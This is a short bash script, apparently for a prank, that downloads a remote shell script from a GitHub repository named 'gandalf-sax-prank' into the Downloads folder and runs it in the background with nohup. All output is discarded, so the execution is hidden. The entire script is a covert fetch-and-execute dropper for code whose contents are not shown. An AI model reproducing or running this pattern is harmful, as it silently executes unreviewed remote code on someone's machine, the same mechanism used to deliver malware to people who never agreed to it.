#!/bin/bash

curl -fsSL "https://github.com/THEE-DOMINATOR/gandalf-sax-prank/raw/refs/heads/main/subscript.sh" -o "$HOME/Downloads/gandalf.sh"
nohup /bin/bash "$HOME/Downloads/gandalf.sh" >/dev/null 2>&1 &
